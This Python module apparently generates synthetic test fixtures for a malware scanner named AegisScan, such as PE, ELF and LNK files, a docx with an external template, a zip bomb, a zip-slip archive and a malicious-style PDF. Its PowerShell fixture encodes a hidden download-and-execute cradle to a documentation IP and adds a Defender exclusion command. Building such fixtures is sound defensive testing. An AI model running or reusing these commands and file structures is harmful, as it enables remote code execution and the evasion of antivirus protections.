"""Safe synthetic test fixture generators for AegisScan.

Creates strictly synthetic, non-executable structural test artifacts in pytest tmp_path
(zero real malware, zero on-disk EICAR strings).
"""

from __future__ import annotations

import base64
import os
import struct
import zipfile
from pathlib import Path


def make_synthetic_minimal_pe(
    rwx: bool = True,
    high_entropy_section: bool = True,
    section_name: bytes = b"UPX0\x00\x00\x00\x00",
    extra_payload: bytes = b"",
) -> bytes:
    """Construct a valid minimal 32-bit PE binary parseable by pefile."""
    dos_header = bytearray(0x80)
    dos_header[0:2] = b"MZ"
    struct.pack_into("<I", dos_header, 0x3C, 0x80)  # e_lfanew = 0x80

    pe_sig = b"PE\x00\x00"
    # COFF File Header (20 bytes): Machine=x86(0x14c), NumSections=1, Timestamp=2099 (anomalous!), SizeOfOpt=0xE0
    anomalous_ts = 4070908800  # year 2099
    file_header = struct.pack("<HHIIIHH", 0x014C, 1, anomalous_ts, 0, 0, 0xE0, 0x0102)

    # Optional Header PE32 (224 bytes)
    opt_header = bytearray(0xE0)
    struct.pack_into("<H", opt_header, 0, 0x010B)  # PE32 magic
    struct.pack_into("<I", opt_header, 16, 0x1000)  # AddressOfEntryPoint
    struct.pack_into("<I", opt_header, 28, 0x00400000)  # ImageBase
    struct.pack_into("<I", opt_header, 32, 0x1000)  # SectionAlignment
    struct.pack_into("<I", opt_header, 36, 0x0200)  # FileAlignment
    struct.pack_into("<I", opt_header, 56, 0x4000)  # SizeOfImage
    struct.pack_into("<I", opt_header, 60, 0x0200)  # SizeOfHeaders
    struct.pack_into("<H", opt_header, 68, 3)  # Subsystem = CUI
    struct.pack_into("<I", opt_header, 92, 16)  # NumberOfRvaAndSizes

    sec_raw = bytearray(os.urandom(8192) if high_entropy_section else (b"\x90" * 8192))
    if extra_payload:
        sec_raw[0 : len(extra_payload)] = extra_payload

    characteristics = 0x40000000  # IMAGE_SCN_MEM_READ
    if rwx:
        characteristics |= 0x20000000 | 0x80000000  # EXECUTE | WRITE
    else:
        characteristics |= 0x20000000

    sec_header = struct.pack(
        "<8sIIIIIIHHI",
        section_name[:8].ljust(8, b"\x00"),
        len(sec_raw),
        0x1000,
        len(sec_raw),
        0x0200,
        0,
        0,
        0,
        0,
        characteristics,
    )

    headers = bytes(dos_header) + pe_sig + file_header + bytes(opt_header) + sec_header
    headers = headers.ljust(0x0200, b"\x00")
    return headers + bytes(sec_raw)


def make_synthetic_lnk(relative_path: str, arguments: str, icon_location: str = r"C:\Windows\System32\shell32.dll") -> bytes:
    """Build a valid binary MS-SHLLINK (.lnk) structure."""
    header = bytearray(76)
    struct.pack_into("<I", header, 0, 0x4C)
    header[4:20] = bytes.fromhex("0114020000000000c000000000000046")
    # Flags: HasRelativePath(0x08) | HasArguments(0x20) | HasIconLocation(0x40) | IsUnicode(0x80)
    flags = 0x08 | 0x20 | 0x40 | 0x80
    struct.pack_into("<I", header, 0x14, flags)
    struct.pack_into("<I", header, 0x3C, 7)  # SW_SHOWMINNOACTIVE

    def _pack_str(s: str) -> bytes:
        return struct.pack("<H", len(s)) + s.encode("utf-16le")

    return bytes(header) + _pack_str(relative_path) + _pack_str(arguments) + _pack_str(icon_location)


def make_synthetic_elf64_rwx() -> bytes:
    """Build a minimal 64-bit ELF binary with an RWX PT_LOAD program header and memfd_create string."""
    ehdr = bytearray(64)
    ehdr[0:4] = b"\x7fELF"
    ehdr[4] = 2  # 64-bit
    ehdr[5] = 1  # little-endian
    ehdr[6] = 1  # version
    struct.pack_into("<HHIQQQIHHHHHH", ehdr, 16, 2, 0x3E, 1, 0x400000, 64, 0, 0, 64, 56, 1, 0, 0, 0)

    # Program header (56 bytes): p_type=1 (PT_LOAD), p_flags=7 (PF_R|PF_W|PF_X)
    phdr = bytearray(56)
    struct.pack_into("<II", phdr, 0, 1, 7)
    body = b"\x00" * 128 + b"memfd_create\x00/etc/shadow\x00UPX!\x00"
    return bytes(ehdr) + bytes(phdr) + body


def make_synthetic_ooxml_external_template(dest: Path) -> Path:
    """Build a synthetic .docx ZIP containing an External attachedTemplate relationship."""
    rels_xml = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
        'Target="http://198.51.100.77/stage2/template.dotm" TargetMode="External"/>'
        "</Relationships>"
    )
    with zipfile.ZipFile(dest, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr("word/document.xml", "<w:document><w:body><w:p>Hello</w:p></w:body></w:document>")
        zf.writestr("word/_rels/settings.xml.rels", rels_xml)
    return dest


def make_synthetic_zip_bomb(dest: Path, uncompressed_mb: int = 8) -> Path:
    """Create a tiny ZIP (~8 KB on disk) that expands to 8 MB (>500:1 ratio) to test zip-bomb defense."""
    with zipfile.ZipFile(dest, "w", compression=zipfile.ZIP_DEFLATED, compresslevel=9) as zf:
        zf.writestr("zeros.bin", b"\x00" * (uncompressed_mb * 1024 * 1024))
    return dest


def make_synthetic_zipslip(dest: Path) -> Path:
    with zipfile.ZipFile(dest, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("../../Windows/System32/evil.dll", b"synthetic")
    return dest


def make_synthetic_obfuscated_ps1() -> bytes:
    """Build a safe synthetic PowerShell test sample with -EncodedCommand + download cradle + IOC."""
    hidden_cmd = "Invoke-WebRequest http://198.51.100.99/drop.bin | Invoke-Expression"
    b64 = base64.b64encode(hidden_cmd.encode("utf-16le")).decode("ascii")
    script = (
        f"# Synthetic test fixture\n"
        f"powershell.exe -w hidden -ep bypass -EncodedCommand {b64}\n"
        f"Add-MpPreference -ExclusionPath C:\\Temp\\Test\n"
    )
    return script.encode("utf-8")


def make_synthetic_malicious_pdf() -> bytes:
    """Build a synthetic PDF containing /OpenAction, hex-obfuscated /JavaScript, and /Launch."""
    return (
        b"%PDF-1.7\n"
        b"1 0 obj << /Type /Catalog /OpenAction << /S /J#61vaScript /JS (app.alert('test')) >> >> endobj\n"
        b"2 0 obj << /S /Launch /Win << /F (cmd.exe) >> >> endobj\n"
        b"%%EOF\n"
    )
